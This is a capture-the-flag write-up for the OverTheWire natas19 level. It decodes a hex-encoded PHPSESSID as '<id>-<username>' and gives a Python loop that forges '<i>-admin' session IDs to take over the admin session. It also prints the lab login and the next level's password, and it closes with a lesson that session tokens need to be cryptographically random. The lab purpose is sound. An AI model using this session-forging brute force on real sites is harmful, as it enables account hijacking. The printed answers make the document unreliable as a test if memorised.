INSTRUCTION:

http://natas19.natas.labs.overthewire.org
username: natas19   password: 4IwIrekcuZlA9OsjOkoUtwU6lhokCPYs
The page warns it's "mostly the same as natas18, except this time the session IDs are not sequential". Goal: become admin -> natas20 password.

SOLUTION:

so they fixed the "plain integer" weakness from natas18... but only by ENCODING it, not by making it random. first i log in as a regular user and grab my PHPSESSID cookie. it looks like a hex blob. i hex-decode it:
  echo 3433382d61646d696e | xxd -r -p     # example
and it turns into something human-readable like:
  <number>-<username>     e.g. 281-natas19

so the "non-sequential" id is just hex( "<id>-<username>" ). the admin's session is hex( "<id>-admin" ) for some id in the same small 1..640 range. predictable again. i just generate every "<i>-admin", hex-encode it, and try it as PHPSESSID:

  import requests
  from requests.auth import HTTPBasicAuth
  for i in range(1,641):
      s="%d-admin"%i
      sid="".join(hex(ord(c))[2:] for c in s)        # ascii -> hex
      r=requests.get("http://natas19.natas.labs.overthewire.org/",
                     auth=HTTPBasicAuth("natas19","4IwIrekcuZlA9OsjOkoUtwU6lhokCPYs"),
                     cookies={"PHPSESSID":sid})
      if "regular user" not in r.text:
          print(i,r.text); break

one hits the admin page:
eofm3Wsshxc5bwtVnEuGIlr7ivb9KABF

password for natas20:
eofm3Wsshxc5bwtVnEuGIlr7ivb9KABF

KNOWLEDGE:

encoding is NOT randomness. hex (or base64) only obscures a value, it doesn't add entropy, so "281-natas19" -> hex looks scary but is fully reversible and the underlying value is still a tiny predictable number + a known word. the lesson from 18+19 together: if you can figure out the STRUCTURE of a session id, you can forge other users' ids. session tokens have to be cryptographically random so their structure tells an attacker nothing and the space is too big to enumerate.
